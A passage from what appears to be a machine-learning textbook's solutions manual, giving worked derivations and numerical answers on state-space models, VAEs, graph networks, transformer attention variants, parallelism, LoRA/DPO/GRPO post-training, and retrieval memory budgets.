L_{t, s} = \prod_{k=s+1}^{t} a_k = \underbrace{\left(\prod_{k=m+1}^{t} a_k\right)}_{u_t} \underbrace{\left(\prod_{k=s+1}^{m} a_k\right)}_{v_s} \quad \Longrightarrow \quad \mathbf{L}_{m+1:L,\, 1:m} = \mathbf{u}\mathbf{v}^\top
$$

Because $\mathbf{u}\mathbf{v}^\top$ is the outer product of two column vectors, $\mathrm{rank}(\mathbf{L}_{m+1:L,\, 1:m}) \le 1$ (equal to $1$ whenever $a_k > 0$). Consequently, the entire influence of chunk $1 \dots m$ on all subsequent chunks factors through the single boundary state $\mathbf{h}_m = \sum_{s=1}^m v_s \mathbf{b}_s x_s \in \mathbb{R}^{d_{\mathrm{state}}}$, enabling `Mamba-2` to execute intra-chunk dense `BF16` Tensor Core `GEMM`s while passing only one $d_{\mathrm{state}}$-vector across chunk boundaries.

### Solution 10.3

**(a) First-principles diagonal Gaussian KL integration:** Because both $q_\phi(\mathbf{z} \mid \mathbf{x}) = \prod_{j=1}^d \mathcal{N}(z_j; \mu_j, \sigma_j^2)$ and $p(\mathbf{z}) = \prod_{j=1}^d \mathcal{N}(z_j; 0, 1)$ factorize across coordinates, $D_{\mathrm{KL}}(q_\phi \parallel p) = \sum_{j=1}^d \mathbb{E}_{q_j}[\ln q_j(z_j) - \ln p_j(z_j)]$. Substituting $\ln q_j(z_j) = -\frac{1}{2}\ln(2\pi) - \frac{1}{2}\ln \sigma_j^2 - \frac{(z_j - \mu_j)^2}{2\sigma_j^2}$ and $\ln p_j(z_j) = -\frac{1}{2}\ln(2\pi) - \frac{z_j^2}{2}$, and applying $\mathbb{E}_{q_j}[(z_j - \mu_j)^2] = \sigma_j^2$ and $\mathbb{E}_{q_j}[z_j^2] = \mu_j^2 + \sigma_j^2$:

$$
D_{\mathrm{KL}}(q_\phi \parallel p) = \sum_{j=1}^{d} \left(-\frac{1}{2}\ln \sigma_j^2 - \frac{\sigma_j^2}{2\sigma_j^2} + \frac{\mu_j^2 + \sigma_j^2}{2}\right) = -\frac{1}{2}\sum_{j=1}^{d} \left(1 + \ln \sigma_j^2 - \mu_j^2 - \sigma_j^2\right)
$$

Setting partial derivatives to zero gives $\frac{\partial D_{\mathrm{KL}}}{\partial \mu_j} = \mu_j = 0 \implies \mu_j^* = 0$ and $\frac{\partial D_{\mathrm{KL}}}{\partial (\sigma_j^2)} = \frac{1}{2}\left(1 - \frac{1}{\sigma_j^2}\right) = 0 \implies (\sigma_j^2)^* = 1$, attaining the unique global minimum $D_{\mathrm{KL}} = 0$.

**(b) Reduction-mismatch effective $\beta_{\mathrm{eff}}$ inflation:** Under $p_\theta(\mathbf{x} \mid \mathbf{z}) = \mathcal{N}(\hat{\mathbf{x}}, \mathbf{I}_{D_{\mathrm{input}}})$, the true negative log-likelihood (dropping constant $\frac{D_{\mathrm{input}}}{2}\ln(2\pi)$) sums over all $D_{\mathrm{input}} = 12{,}288$ channels/pixels: $-\ln p_\theta(\mathbf{x} \mid \mathbf{z}) = \frac{1}{2}\|\mathbf{x} - \hat{\mathbf{x}}\|_2^2$. Minimizing `0.5 * F.mse_loss(x_hat, x, reduction="mean") + 1.0 * kl_div` instead optimizes:

$$
\frac{1}{12{,}288}\left(\frac{1}{2}\|\mathbf{x} - \hat{\mathbf{x}}\|_2^2\right) + D_{\mathrm{KL}} = \frac{1}{12{,}288}\left(\frac{1}{2}\|\mathbf{x} - \hat{\mathbf{x}}\|_2^2 + \underbrace{12{,}288}_{\beta_{\mathrm{eff}}} \, D_{\mathrm{KL}}\right)
$$

The engineer has inadvertently trained a $\beta$-VAE with **$\beta_{\mathrm{eff}} = 12{,}288$**, crushing latent mutual information so $q_\phi(\mathbf{z} \mid \mathbf{x}) \to \mathcal{N}(\mathbf{0}, \mathbf{I}_d)$ immediately.

---

## Chapter 11 Solutions — Graph Neural Networks and Geometric Equivariance

### Solution 11.1

**(a) Static ranking collapse of original `GAT`:** When $\gamma = 1$, $e_{ij}^{\mathrm{GAT}} = \mathbf{a}^\top \mathbf{W}_q \mathbf{h}_i + \mathbf{a}^\top \mathbf{W}_k \mathbf{h}_j$; because the query term $\mathbf{a}^\top \mathbf{W}_q \mathbf{h}_i$ is independent of key index $j$, $\arg\max_j e_{ij}^{\mathrm{GAT}} = \arg\max_j (\mathbf{a}^\top \mathbf{W}_k \mathbf{h}_j)$ is constant across all queries $i$. Similarly, if $a_r \ge 0$ for all $r$ with $\mathbf{a} \neq \mathbf{0}$ (so at least one coordinate $a_{r^*} > 0$) and key $j^*$ satisfies $(\mathbf{W}_k \mathbf{h}_{j^*})_r > (\mathbf{W}_k \mathbf{h}_j)_r$ for every coordinate $r$ and $j \neq j^*$, strict monotonicity of $\mathrm{LeakyReLU}$ guarantees $\mathrm{LeakyReLU}((\mathbf{W}_q \mathbf{h}_i + \mathbf{W}_k \mathbf{h}_{j^*})_r) > \mathrm{LeakyReLU}((\mathbf{W}_q \mathbf{h}_i + \mathbf{W}_k \mathbf{h}_j)_r)$ for every query $i$; taking the non-negative weighted sum with $\mathbf{a} \neq \mathbf{0}$ yields $e_{ij^*}^{\mathrm{GAT}} > e_{ij}^{\mathrm{GAT}}$ for all $j \neq j^*$, forcing $\arg\max_j e_{ij}^{\mathrm{GAT}} = j^*$ globally and making the identity bijection $i \mapsto i$ impossible for $K \ge 2$.

**(b) Explicit dynamic `GATv2` weight construction:** Over one-hot vectors $\mathbf{h}_i = \mathbf{e}_i \in \mathbb{R}^K$ with hidden width $d' = K$ and $\gamma = 0.01$, choose $\mathbf{W}_{\mathrm{src}} = 2\mathbf{I}_K - \mathbf{1}_K \mathbf{1}_K^\top$, $\mathbf{W}_{\mathrm{dst}} = 2\mathbf{I}_K - \mathbf{1}_K \mathbf{1}_K^\top$, and $\mathbf{a} = \mathbf{1}_K$:
- **Diagonal match ($j = i$):** $(\mathbf{W}_{\mathrm{src}} + \mathbf{W}_{\mathrm{dst}})\mathbf{e}_i = 4\mathbf{e}_i - 2\mathbf{1}_K$ has $+2$ at coordinate $i$ and $-2$ at all $K - 1$ other coordinates, yielding $e_{ii} = 2 + (K - 1)(-2\gamma) = 2 - 0.02(K - 1)$.
- **Off-diagonal mismatch ($j \neq i$):** $\mathbf{W}_{\mathrm{src}}\mathbf{e}_j + \mathbf{W}_{\mathrm{dst}}\mathbf{e}_i = 2\mathbf{e}_j + 2\mathbf{e}_i - 2\mathbf{1}_K$ has $0$ at coordinates $\{i, j\}$ and $-2$ at the remaining $K - 2$ coordinates, yielding $e_{ij} = -0.02(K - 2)$.

For every query $i$ and $j \neq i$, $e_{ii} - e_{ij} = 2 - 0.02 = 1.98 > 0$, proving $\arg\max_j e_{ij} = i$ uniquely.

### Solution 11.2

**(a) $O(3)$-equivariance and translation invariance of conservative forces:** Let $\tilde{\mathbf{r}}_k = \mathbf{Q}\mathbf{r}_k + \mathbf{t}$ ($\tilde{\mathbf{R}} = \mathbf{R}\mathbf{Q}^\top + \mathbf{1}\mathbf{t}^\top$). Differentiating the $E(3)$-invariance law $U_\theta(\tilde{\mathbf{R}}) = U_\theta(\mathbf{R})$ with respect to $\mathbf{r}_i$ via the multivariate chain rule ($\frac{\partial \tilde{\mathbf{r}}_i}{\partial \mathbf{r}_i} = \mathbf{Q}$):

$$
\nabla_{\mathbf{r}_i} U_\theta(\mathbf{R}) = \left(\frac{\partial \tilde{\mathbf{r}}_i}{\partial \mathbf{r}_i}\right)^\top \nabla_{\tilde{\mathbf{r}}_i} U_\theta(\tilde{\mathbf{R}}) = \mathbf{Q}^\top \nabla_{\tilde{\mathbf{r}}_i} U_\theta(\tilde{\mathbf{R}})
$$

Left-multiplying by $-\mathbf{Q}$ and invoking orthogonality $\mathbf{Q}\mathbf{Q}^\top = \mathbf{I}_3$ yields $\mathbf{F}_i(\tilde{\mathbf{R}}) = -\nabla_{\tilde{\mathbf{r}}_i} U_\theta(\tilde{\mathbf{R}}) = \mathbf{Q}\mathbf{F}_i(\mathbf{R})$.

**(b) Exact conservation of total linear momentum:** Define $g(\mathbf{t}) = U_\theta(\mathbf{r}_1 + \mathbf{t}, \dots, \mathbf{r}_n + \mathbf{t}) = U_\theta(\mathbf{r}_1, \dots, \mathbf{r}_n)$. Since $g(\mathbf{t})$ is constant in $\mathbf{t}$, its gradient at $\mathbf{t} = \mathbf{0}$ vanishes:

$$
\mathbf{0} = \left.\nabla_{\mathbf{t}} g(\mathbf{t})\right|_{\mathbf{t}=\mathbf{0}} = \sum_{i=1}^{n} \nabla_{\mathbf{r}_i} U_\theta(\mathbf{R}) = -\sum_{i=1}^{n} \mathbf{F}_i(\mathbf{R}) \quad \Longrightarrow \quad \sum_{i=1}^{n} \mathbf{F}_i(\mathbf{R}) = \mathbf{0}
$$

### Solution 11.3

**(a) Exact dumbbell multi-hop propagation weights ($m = 10$):** Non-bridge clique nodes $s \in K_{10}^{(A)} \setminus \{u\}$ and $w \in K_{10}^{(B)} \setminus \{v\}$ have degree $m - 1 = 9$, while bridge endpoints $u, v$ have degree $(m - 1) + 1 = 10$. Under $\mathbf{P}_{\mathrm{rw}} = \mathbf{D}^{-1}\mathbf{A}$ (entry $(i, j) = A_{ij} / \deg(i)$), the unique $2$-hop path from $s$ to $v$ is $s \to u \to v$, and the unique $3$-hop path from $s$ to $w$ is $s \to u \to v \to w$:

$$
\left(\mathbf{P}_{\mathrm{rw}}^2\right)_{v, s} = \frac{1}{\deg(v)} \cdot \frac{1}{\deg(u)} = \frac{1}{10 \times 10} = \frac{1}{100} = 0.01, \qquad \left(\mathbf{P}_{\mathrm{rw}}^3\right)_{w, s} = \frac{1}{\deg(w)}\left(\mathbf{P}_{\mathrm{rw}}^2\right)_{v, s} = \frac{1}{9 \times 100} = \frac{1}{900} \approx 1.111 \times 10^{-3}
$$

**(b) Cross-bridge Jacobian bound and virtual supernode relief:** From $\mathbf{h}_w^{(3)} = \sum_k (\mathbf{P}_{\mathrm{rw}}^3)_{w, k} (\mathbf{W}^{(0)}\mathbf{W}^{(1)}\mathbf{W}^{(2)})^\top \mathbf{x}_k$, spectral submultiplicativity with $\|\mathbf{W}^{(l)}\|_2 \le 1$ gives $\left\|\frac{\partial \mathbf{h}_w^{(3)}}{\partial \mathbf{x}_s}\right\|_2 \le (\mathbf{P}_{\mathrm{rw}}^3)_{w, s} \prod_{l=0}^2 \|\mathbf{W}^{(l)}\|_2 \le \frac{1}{900} \approx 1.111 \times 10^{-3}$. Adding a virtual supernode $z$ connected to all $2m = 20$ nodes ($\deg(z) = 20$, $\deg'(w) = 10$) collapses shortest-path distance from $3$ hops to **$2$ hops** ($s \to z \to w$) with $(\mathbf{P}_{\mathrm{super}}^2)_{w, s} = \frac{1}{10} \times \frac{1}{20} = \frac{1}{200} = 5.0 \times 10^{-3}$ ($4.5\times$ stronger sensitivity in one fewer hop, invariant to arbitrary graph diameter).

---

## Chapter 12 Solutions — Inside the Modern Transformer: GQA, MLA, Hybrid SSMs, RoPE, and Sparse MoE

### Solution 12.1

**(a) `MLA` Parameter Count and `BF16` KV-Cache Compression:**
Evaluating $d(d_c' + d_c + d_R) + d_c' n_h(d_h + d_R) + 2 d_c n_h d_h + n_h d_h d$ at $d = 7{,}168, n_h = 128, d_h = 128, d_c = 512, d_c' = 1{,}536, d_R = 64$:
- Latent down-projections + shared rotary key: $7{,}168 \times (1{,}536 + 512 + 64) = 15{,}138{,}816$.
- Query content + rotary up-projections: $1{,}536 \times 128 \times (128 + 64) = 37{,}748{,}736$.
- KV content up-projections: $2 \times 512 \times 128 \times 128 = 16{,}777{,}216$.
- Output projection $\mathbf{W}^O$: $128 \times 128 \times 7{,}168 = 117{,}440{,}512$.

Summing all four blocks yields **$187{,}105{,}280$ parameters/layer** ($\approx 187.11\text{M}$).
Standard `MHA` caches $2 n_h d_h = 32{,}768$ elements/token/layer versus `MLA`'s $d_c + d_R = 576$, delivering a **$32{,}768 / 576 = 56.89\times$ KV-cache reduction**!

**(b) Prefill Uncompressed vs. Naively Absorbed Attention FLOPs ($L = 32{,}768$):**
Using $\mathrm{FLOPs} \approx n_h L^2 (d_{\mathrm{eff}}^{\mathrm{score}} + d_{\mathrm{eff}}^{\mathrm{val}})$ with $L^2 = 1{,}073{,}741{,}824$:
- **Uncompressed prefill ($d_{\mathrm{eff}} = (128 + 64) + 128 = 320$):** $128 \times 2^{30} \times 320 = 43{,}980{,}465{,}111{,}040\text{ FLOPs} \approx \mathbf{43.980\text{ TFLOPs}}$.
- **Naively absorbed `MQA` prefill ($d_{\mathrm{eff}} = (512 + 64) + 512 = 1{,}088$):** $128 \times 2^{30} \times 1{,}088 = 149{,}533{,}581{,}377{,}536\text{ FLOPs} \approx \mathbf{149.534\text{ TFLOPs}}$—a **$3.40\times$ FLOP penalty** ($+105.55\text{ TFLOPs}$ wasted per layer).

### Solution 12.2

**(a) `RoPE` Relative-Offset Invariance and Norm Preservation:**
On each $2 \times 2$ block $j$, direct multiplication plus $\cos\alpha\cos\beta + \sin\alpha\sin\beta = \cos(\beta - \alpha)$ and $\cos\alpha\sin\beta - \sin\alpha\cos\beta = \sin(\beta - \alpha)$ gives:

$$
\left(\mathbf{R}_{\Theta, m}^{(j)}\right)^\top \mathbf{R}_{\Theta, n}^{(j)} = \begin{pmatrix} \cos m\theta_j & \sin m\theta_j \\ -\sin m\theta_j & \cos m\theta_j \end{pmatrix}\begin{pmatrix} \cos n\theta_j & -\sin n\theta_j \\ \sin n\theta_j & \cos n\theta_j \end{pmatrix} = \begin{pmatrix} \cos(n - m)\theta_j & -\sin(n - m)\theta_j \\ \sin(n - m)\theta_j & \cos(n - m)\theta_j \end{pmatrix} = \mathbf{R}_{\Theta, n - m}^{(j)}
$$

Setting $n = m$ yields $\mathbf{R}_{\Theta, m}^\top \mathbf{R}_{\Theta, m} = \mathbf{R}_{\Theta, 0} = \mathbf{I}_{d_k}$, hence $\|\mathbf{R}_{\Theta, m}\mathbf{q}\|_2^2 = \mathbf{q}^\top \mathbf{q} = \|\mathbf{q}\|_2^2$.

**(b) Interleaved-to-Split-Half Permutation Matrix $\boldsymbol{\Pi}$:**
Define $\boldsymbol{\Pi} \in \{0, 1\}^{d_k \times d_k}$ for $j \in \{0, \dots, d_k / 2 - 1\}$ by $\Pi_{j,\, 2j} = 1$, $\Pi_{j + d_k/2,\, 2j + 1} = 1$, and $0$ elsewhere ($\boldsymbol{\Pi}^\top \boldsymbol{\Pi} = \mathbf{I}_{d_k}$).
Permuting head projection rows via $\mathbf{W}_Q^{\mathrm{HF}} = \boldsymbol{\Pi}\mathbf{W}_Q^{\mathrm{Meta}}$ (and $\mathbf{W}_K^{\mathrm{HF}} = \boldsymbol{\Pi}\mathbf{W}_K^{\mathrm{Meta}}$) satisfies $\mathbf{R}_{\mathrm{HF}, m}\mathbf{W}_Q^{\mathrm{HF}}\mathbf{h} = (\boldsymbol{\Pi}\mathbf{R}_{\Theta, m}\boldsymbol{\Pi}^\top)(\boldsymbol{\Pi}\mathbf{W}_Q^{\mathrm{Meta}}\mathbf{h}) = \boldsymbol{\Pi}(\mathbf{R}_{\Theta, m}\mathbf{q}^{\mathrm{Meta}})$, whose inner product $(\boldsymbol{\Pi}\tilde{\mathbf{q}})^\top(\boldsymbol{\Pi}\tilde{\mathbf{k}}) = \tilde{\mathbf{q}}^\top \tilde{\mathbf{k}}$ is bit-identical.

### Solution 12.3

**(a) Simplex Global Minimum of Auxiliary Load Balancing:**
For regularization coefficient $\alpha > 0$, form the Lagrangian $\mathcal{F}(\mathbf{P}, \lambda) = \alpha E \sum_{i=1}^E P_i^2 - \lambda\left(\sum_{i=1}^E P_i - 1\right)$.
Stationarity $\frac{\partial \mathcal{F}}{\partial P_i} = 2\alpha E P_i - \lambda = 0$ implies $P_i^* = \frac{\lambda}{2\alpha E}$; enforcing $\sum_{i=1}^E P_i^* = 1$ yields $P_i^* = 1 / E$.
Because Hessian $\nabla^2_{\mathbf{P}}\mathcal{L}_{\mathrm{aux}} = 2\alpha E \mathbf{I}_E \succ \mathbf{0}$ is strictly positive definite for $\alpha > 0$, uniform routing achieves the unique global minimum $\mathcal{L}_{\mathrm{aux}}^* = \alpha E \cdot E(1/E)^2 = \alpha$, whereas single-expert collapse ($P_1 = 1, P_{i>1} = 0$) incurs $\mathcal{L}_{\mathrm{aux}} = \alpha E$.

**(b) Top-$k$ Unnormalized Gradient Inflation:**
Omitting $\frac{1}{k}$ defines $\tilde{f}_i = k f_i$ with $\sum_{i=1}^E \tilde{f}_i = k$, multiplying the objective to $\tilde{\mathcal{L}}_{\mathrm{aux}} = k \mathcal{L}_{\mathrm{aux}}$ (minimum $k\alpha$) and inflating $\nabla_{\boldsymbol{\theta}_{\mathrm{router}}}\tilde{\mathcal{L}}_{\mathrm{aux}}$ by $8\times$ at $k = 8$—over-regularizing the router against LM cross-entropy unless $\alpha$ is divided by $k$.

---

## Chapter 13 Solutions — Tokenization, Pretraining Data Engines, Scaling Laws, and 5D Parallelism

### Solution 13.1

**(a) Perplexity Trap vs. Vocabulary-Agnostic Bits-Per-Byte:**
Token perplexities are $\mathrm{PPL}_A = e^{2.10} \approx 8.1662$ and $\mathrm{PPL}_B = e^{2.58} \approx 13.1971$—deceptively making Model B appear inferior.
Converting both to invariant `BPB` over $N_{\mathrm{bytes}} = 10{,}000{,}000$:

$$
\mathrm{BPB}_A = \frac{2.80 \times 10^6}{10.0 \times 10^6} \cdot \frac{2.10}{\ln 2} \approx \mathbf{0.84830\text{ bits/byte}}, \qquad \mathrm{BPB}_B = \frac{2.15 \times 10^6}{10.0 \times 10^6} \cdot \frac{2.58}{\ln 2} \approx \mathbf{0.80026\text{ bits/byte}}
$$

Total corpus negative log-likelihood is $5.880 \times 10^6\text{ nats}$ for Model A versus $5.547 \times 10^6\text{ nats}$ for Model B: **Model B** assigns substantially higher likelihood to the UTF-8 corpus!

**(b) Decoding Steps and KV-Cache Savings:**
Model B reduces total generated tokens and cached KV sequence length by $\frac{2{,}800{,}000 - 2{,}150{,}000}{2{,}800{,}000} = \mathbf{23.21\%}$ ($1.302\times$ fewer decode steps).

### Solution 13.2

**(a) Exact Two-Tile Online Softmax Equivalence:**
Given $m^{(2)} = \max(m^{(1)}, \max(\mathbf{s}^{(2)}))$, expand the updated denominator $\ell^{(2)}$ and unnormalized output $\widetilde{\mathbf{o}}^{(2)}$ using $e^{m^{(1)} - m^{(2)}} e^{s_r^{(1)} - m^{(1)}} = e^{s_r^{(1)} - m^{(2)}}$:

$$
\ell^{(2)} = e^{m^{(1)} - m^{(2)}}\sum_{r \in T_1} e^{s_r^{(1)} - m^{(1)}} + \sum_{q \in T_2} e^{s_q^{(2)} - m^{(2)}} = \sum_{r=1}^{L} e^{s_r - m^{(2)}}
$$

$$
\widetilde{\mathbf{o}}^{(2)} = e^{m^{(1)} - m^{(2)}}\sum_{r \in T_1} e^{s_r^{(1)} - m^{(1)}}\mathbf{v}_r + \sum_{q \in T_2} e^{s_q^{(2)} - m^{(2)}}\mathbf{v}_q = \sum_{r=1}^{L} e^{s_r - m^{(2)}}\mathbf{v}_r
$$

Dividing $\mathbf{o} = \widetilde{\mathbf{o}}^{(2)} / \ell^{(2)}$ cancels $e^{-m^{(2)}}$ between numerator and denominator, matching $\mathrm{softmax}(\mathbf{s})\mathbf{V}$ identically.

**(b) Boundedness of All Exponentiated Terms:**
Because $m^{(2)} \ge m^{(1)}$ and $m^{(2)} \ge s_q^{(2)}$ for all $q \in T_2$, every exponent argument ($m^{(1)} - m^{(2)} \le 0$ and $s_q^{(2)} - m^{(2)} \le 0$) is non-positive, bounding all exponentials safely inside $(0, 1]$ with zero overflow risk.

### Solution 13.3

**(a) 5D Mesh Per-GPU Static Memory Budget ($\Psi = 70 \times 10^9$):**
Mesh size is $N_{\mathrm{TP}} N_{\mathrm{PP}} N_{\mathrm{CP}} N_{\mathrm{DP}} = 8 \times 4 \times 2 \times 8 = 512$ GPUs.
- `BF16` weights ($2\Psi = 140\text{ GB}$) shard across $N_{\mathrm{TP}} N_{\mathrm{PP}} = 32$ ranks: $4.375 \times 10^9\text{ B} = \mathbf{4.075\text{ GiB}}$/GPU.
- `BF16` gradients ($2\Psi = 140\text{ GB}$) shard across $N_{\mathrm{TP}} N_{\mathrm{PP}} = 32$ ranks: $4.375 \times 10^9\text{ B} = \mathbf{4.075\text{ GiB}}$/GPU ($8.750\text{ GB} = \mathbf{8.149\text{ GiB}}$/GPU combined weights + gradients).
- `FP32` master weights + AdamW moments ($12\Psi = 840\text{ GB}$) shard across $N_{\mathrm{TP}} N_{\mathrm{PP}} N_{\mathrm{DP}} = 256$ ranks: $3.28125 \times 10^9\text{ B} = \mathbf{3.056\text{ GiB}}$/GPU.

Total static state is $12.03125\text{ GB} = \mathbf{11.205\text{ GiB}}$/GPU, leaving $80.0 - 11.205 = \mathbf{68.795\text{ GiB}}$/GPU for `CP`-sharded sequence activations and communication buffers.

**(b) Minimum `1F1B` Micro-Batch Count ($p = 4$):**
Enforcing $\frac{p - 1}{m + p - 1} = \frac{3}{m + 3} \le 0.10$ yields $30 \le m + 3 \implies \mathbf{m \ge 27}$ micro-batches per pipeline flush.

---

## Chapter 14 Solutions — Post-Training Alignment: PEFT, DPO, Verifiable-Reward RL, and Test-Time Compute

### Solution 14.1

**(a) Exact `LoRA` Matrix Differentials and Symmetric-Zero Saddle Point:**
Taking the differential of $\mathbf{Y} = \mathbf{X}(\mathbf{W}_0^\top + \frac{\alpha}{r}\mathbf{A}^\top \mathbf{B}^\top)$ gives $d\mathbf{Y} = \frac{\alpha}{r}\mathbf{X}(d\mathbf{A}^\top \mathbf{B}^\top + \mathbf{A}^\top d\mathbf{B}^\top)$.
Substituting into $d\mathcal{L} = \mathrm{Tr}(\mathbf{G}^\top d\mathbf{Y})$ and cycling traces ($\mathrm{Tr}(\mathbf{U}\mathbf{V}) = \mathrm{Tr}(\mathbf{V}\mathbf{U})$):

$$
d\mathcal{L} = \mathrm{Tr}\!\left(\left(\frac{\alpha}{r}\mathbf{G}^\top \mathbf{X}\mathbf{A}^\top\right)^\top d\mathbf{B}\right) + \mathrm{Tr}\!\left(\left(\frac{\alpha}{r}\mathbf{B}^\top \mathbf{G}^\top \mathbf{X}\right)^\top d\mathbf{A}\right) \implies \nabla_{\mathbf{B}}\mathcal{L} = \frac{\alpha}{r}\mathbf{G}^\top(\mathbf{X}\mathbf{A}^\top),\;\; \nabla_{\mathbf{A}}\mathcal{L} = \frac{\alpha}{r}\mathbf{B}^\top \mathbf{G}^\top \mathbf{X}
$$

If $(\mathbf{A}^{(0)}, \mathbf{B}^{(0)}) = (\mathbf{0}, \mathbf{0})$, both gradients vanish identically at $t = 0$, trapping $(\mathbf{A}^{(t)}, \mathbf{B}^{(t)}) = (\mathbf{0}, \mathbf{0})$ for all $t \ge 1$.

**(b) `SwiGLU` `LoRA` Parameter Fraction ($d_{\mathrm{model}} = 4{,}096, d_{\mathrm{ff}} = 14{,}336, r = 32$):**
Base `SwiGLU` contains $3 \times 4{,}096 \times 14{,}336 = 176{,}160{,}768$ frozen weights.
Rank-$32$ `LoRA` across all three projections ($\mathbf{W}_g, \mathbf{W}_u, \mathbf{W}_d$) trains $3 \times 32 \times (4{,}096 + 14{,}336) = 1{,}769{,}472$ parameters—an exact fraction of $\frac{9}{896} \approx \mathbf{1.0045\%}$.

### Solution 14.2

**(a) Global Optimality of $\pi^*$ and Partition Cancellation:**
Rewrite the KL-regularized objective by multiplying and dividing inside the logarithm by $Z(x) = \sum_{y'} \pi_{\mathrm{ref}}(y' \mid x)\exp(r(x, y') / \beta)$:

$$
\mathbb{E}_{y \sim \pi}[r(x, y)] - \beta D_{\mathrm{KL}}(\pi \| \pi_{\mathrm{ref}}) = -\beta\,\mathbb{E}_{y \sim \pi}\!\left[\ln \frac{\pi(y \mid x)}{\frac{1}{Z(x)}\pi_{\mathrm{ref}}(y \mid x)\exp(r(x, y)/\beta)}\right] + \beta \ln Z(x) = -\beta D_{\mathrm{KL}}(\pi \| \pi^*) + \beta \ln Z(x)
$$

Because $Z(x)$ is independent of $\pi$ and $D_{\mathrm{KL}}(\pi \| \pi^*) \ge 0$ with unique root $\pi = \pi^*$, $\pi^*$ is the unique global maximizer.
Substituting $r(x, y) = \beta \ln \frac{\pi^*(y \mid x)}{\pi_{\mathrm{ref}}(y \mid x)} + \beta \ln Z(x)$ into $r(x, y_w) - r(x, y_l)$ cancels $+\beta \ln Z(x) - \beta \ln Z(x) = 0$ identically.

**(b) `DPO` Margin-Weighted Policy Gradient:**
Let $\hat{r}_\theta(x, y) = \beta \ln \frac{\pi_\theta(y \mid x)}{\pi_{\mathrm{ref}}(y \mid x)}$. Using $\frac{d}{du}(-\ln \sigma(u)) = -\sigma(-u)$:

$$
\nabla_\theta \mathcal{L}_{\mathrm{DPO}} = -\beta\,\sigma\!\left(\hat{r}_\theta(x, y_l) - \hat{r}_\theta(x, y_w)\right)\left(\nabla_\theta \ln \pi_\theta(y_w \mid x) - \nabla_\theta \ln \pi_\theta(y_l \mid x)\right)
$$

When $\pi_\theta$ misranks $y_l$ above $y_w$ ($\hat{r}_\theta(x, y_l) \gg \hat{r}_\theta(x, y_w)$), $\sigma(\cdot) \to 1$ applies maximum corrective torque; once $\hat{r}_\theta(x, y_w) \gg \hat{r}_\theta(x, y_l)$, $\sigma(\cdot) \to 0$ prevents over-optimization.

### Solution 14.3

**(a) Convexity and Unbiasedness of the Schulman $k_3$ KL Estimator:**
Because $f(\Delta) = e^\Delta$ has $f''(\Delta) = e^\Delta > 0$ everywhere, supporting-hyperplane convexity at $\Delta = 0$ guarantees $e^\Delta \ge 1 + \Delta$, so $k_3(\Delta) = e^\Delta - \Delta - 1 \ge 0$ with equality iff $\Delta = 0 \iff \pi_\theta(y_t \mid h_t) = \pi_{\mathrm{ref}}(y_t \mid h_t)$.
Taking the expectation under $y \sim \pi_\theta(\cdot \mid h_t)$ with $\Delta(y) = \ln \frac{\pi_{\mathrm{ref}}(y)}{\pi_\theta(y)}$:

$$
\mathbb{E}_{y \sim \pi_\theta}[k_3(\Delta)] = \sum_{y} \pi_\theta(y)\left(\frac{\pi_{\mathrm{ref}}(y)}{\pi_\theta(y)} + \ln \frac{\pi_\theta(y)}{\pi_{\mathrm{ref}}(y)} - 1\right) = 1 + D_{\mathrm{KL}}(\pi_\theta \| \pi_{\mathrm{ref}}) - 1 = D_{\mathrm{KL}}(\pi_\theta \| \pi_{\mathrm{ref}})
$$

**(b) Vanilla `GRPO` vs. `DAPO` Per-Token Penalty Weights ($G = 4$):**
For $\mathbf{r} = [1, 0, 0, 0]$, $\mu_r = 0.25$ and $\sigma_r = \frac{\sqrt{3}}{4} \approx 0.43301$, giving $A_1 = +\sqrt{3} \approx +1.73205$ and $A_2 = A_3 = A_4 = -\frac{1}{\sqrt{3}} \approx -0.57735$.
- **Vanilla `GRPO` ($\frac{A_i}{G \lvert y_i \rvert}$):** Concise $250$-token failure $y_2$ receives per-token weight $-\frac{1}{4(250)\sqrt{3}} \approx \mathbf{-5.774 \times 10^{-4}}$, whereas rambling $1{,}000$-token failure $y_4$ receives $-\frac{1}{4(1{,}000)\sqrt{3}} \approx \mathbf{-1.443 \times 10^{-4}}$ (**$4\times$ weaker per-token penalty**, incentivizing failed trajectories to ramble!).
- **`DAPO` ($\frac{A_i}{\sum_{j=1}^4 \lvert y_j \rvert}$, total $2{,}000$ tokens):** Every failed token across $y_2, y_3, y_4$ receives the identical unbiased penalty $-\frac{1}{2{,}000\sqrt{3}} \approx \mathbf{-2.887 \times 10^{-4}}$.

---

## Chapter 15 Solutions — Retrieval-Augmented Generation: Dense Indexing, Hybrid Fusion, ColPali, and Agentic Search

### Solution 15.1

**(a) Full `FP16` DRAM Vector Footprint ($d = 1024, N = 20 \times 10^6$):**
At $2\text{ bytes/coordinate} = 2{,}048\text{ bytes/vector}$:

$$
\mathrm{Bytes}_{\mathrm{FP16}} = (20 \times 10^6) \times 1024 \times 2 = 40{,}960{,}000{,}000\text{ bytes} = \mathbf{40.96\text{ GB}} \approx \mathbf{38.15\text{ GiB}}
$$

**(b) Binary-Quantized $m = 256$-Bit Matryoshka Prefix Footprint, DRAM Compression, and NVMe Rescore Latency:**
At $256 / 8 = 32\text{ bytes/vector}$ in DRAM:

$$
\mathrm{Bytes}_{\mathrm{bin256}} = (20 \times 10^6) \times 32 = 640{,}000{,}000\text{ bytes} = \mathbf{0.64\text{ GB}} \approx \mathbf{0.60\text{ GiB}}
$$

The in-RAM compression factor is $2{,}048 / 32 = \mathbf{64.0\times}$, shrinking DRAM usage below $1\text{ GB}$ while full $2\text{ KiB}$ `FP16` vectors reside on NVMe SSD. Dispatching $K_1 = 400$ independent $2\text{ KiB}$ random page reads across $Q = 32$ parallel NVMe I/O queues at $t_{\mathrm{io}} = 80\;\mu\text{s}$ requires $\lceil 400 / 32 \rceil = 13$ synchronous waves, giving $13 \times 80\;\mu\text{s} = 1{,}040\;\mu\text{s} = \mathbf{1.04\text{ ms}}$ ($\mathbf{1.00\text{ ms}}$ under continuous asynchronous queue replenishment)—well inside a $10\text{ ms}$ retrieval SLA.

### Solution 15.2

**(a) Post-Filter Starvation Probability at $K_0 = 25$ and Expected-Count Depth ($\mathbb{E}[X] \ge 5$):**
Let $X \sim \mathrm{Binomial}(K_0, \rho)$ count authorized chunks inside the unfiltered global top $K_0$ neighbors for $\rho = 0.02$:

$$
P(X = 0 \mid K_0 = 25) = (1 - \rho)^{25} = (0.98)^{25} \approx \mathbf{0.6035} \quad (\mathbf{60.35\%})
$$

More than three-fifths of queries return zero authorized context. Requiring $\mathbb{E}[X] = \rho K_0 \ge 5$ in expectation yields $K_0 \ge 5 / 0.02 = \mathbf{250}$.

